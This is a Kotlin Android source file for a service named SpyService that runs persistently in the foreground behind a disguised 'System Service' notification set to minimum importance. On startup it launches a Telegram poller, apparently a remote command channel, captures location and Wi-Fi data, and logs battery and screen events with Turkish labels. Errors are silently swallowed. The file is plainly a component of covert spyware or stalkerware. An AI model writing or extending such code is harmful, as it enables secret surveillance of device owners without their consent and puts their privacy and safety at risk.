package com.sync.notify

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.os.Build
import android.os.IBinder
import androidx.core.content.ContextCompat

class SpyService: Service() {

 private var batteryReceiver: BroadcastReceiver? = null
 private var screenReceiver: BroadcastReceiver? = null

 override fun onCreate() {
 super.onCreate()
 createChannel()
 startForeground(1, buildNotification())
 registerReceivers()
 TelegramPoller.start(this)
 LocationTracker.capture(this)
 WifiReader.capture(this)
 }

 override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
 return START_STICKY
 }

 override fun onDestroy() {
 unregisterReceivers()
 super.onDestroy()
 }

 override fun onBind(intent: Intent?): IBinder? = null

 private fun createChannel() {
 if (Build.VERSION.SDK_INT >= 26) {
 val ch = NotificationChannel(
 "spy",
 "System Service",
 NotificationManager.IMPORTANCE_MIN
 )
 ch.setShowBadge(false)
 val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
 nm.createNotificationChannel(ch)
 }
 }

 private fun buildNotification(): Notification {
 val builder = if (Build.VERSION.SDK_INT >= 26)
 Notification.Builder(this, "spy")
 else
 Notification.Builder(this)

 return builder
.setContentTitle("System Service")
.setContentText("Çalışıyor")
.setSmallIcon(android.R.drawable.ic_menu_info_details)
.build()
 }

 private fun registerReceivers() {
 batteryReceiver = object: BroadcastReceiver() {
 override fun onReceive(context: Context, intent: Intent) {
 try {
 val level = intent.getIntExtra("level", -1)
 val scale = intent.getIntExtra("scale", 100)
 val status = intent.getIntExtra("status", -1)
 val plugged = intent.getIntExtra("plugged", 0)
 if (level >= 0 && scale > 0) {
 val pct = level * 100 / scale
 val statusText = when (status) {
 2 -> "Şarj oluyor"
 3 -> "Şarjdan çıkarıldı"
 4 -> "Şarj ediliyor"
 5 -> "Tam dolu"
 else -> "Pil durumu"
 }
 val plugText = when (plugged) {
 1 -> "AC adaptör"
 2 -> "USB"
 4 -> "Kablosuz"
 else -> "Yok"
 }
 DataStore.add(context, "PIL", "$statusText - %$pct", "Kaynak: $plugText")
 }
 } catch (e: Exception) {
 }
 }
 }
 ContextCompat.registerReceiver(
 this,
 batteryReceiver,
 IntentFilter(Intent.ACTION_BATTERY_CHANGED),
 ContextCompat.RECEIVER_NOT_EXPORTED
 )

 screenReceiver = object: BroadcastReceiver() {
 override fun onReceive(context: Context, intent: Intent) {
 try {
 when (intent.action) {
 Intent.ACTION_SCREEN_ON -> DataStore.add(context, "EKRAN", "Ekran açıldı", "")
 Intent.ACTION_SCREEN_OFF -> DataStore.add(context, "EKRAN", "Ekran kapandı", "")
 }
 } catch (e: Exception) {
 }
 }
 }
 val filter = IntentFilter()
 filter.addAction(Intent.ACTION_SCREEN_ON)
 filter.addAction(Intent.ACTION_SCREEN_OFF)
 ContextCompat.registerReceiver(
 this,
 screenReceiver,
 filter,
 ContextCompat.RECEIVER_NOT_EXPORTED
 )
 }

 private fun unregisterReceivers() {
 batteryReceiver?.let {
 try { unregisterReceiver(it) } catch (e: Exception) { }
 }
 screenReceiver?.let {
 try { unregisterReceiver(it) } catch (e: Exception) { }
 }
 }
}
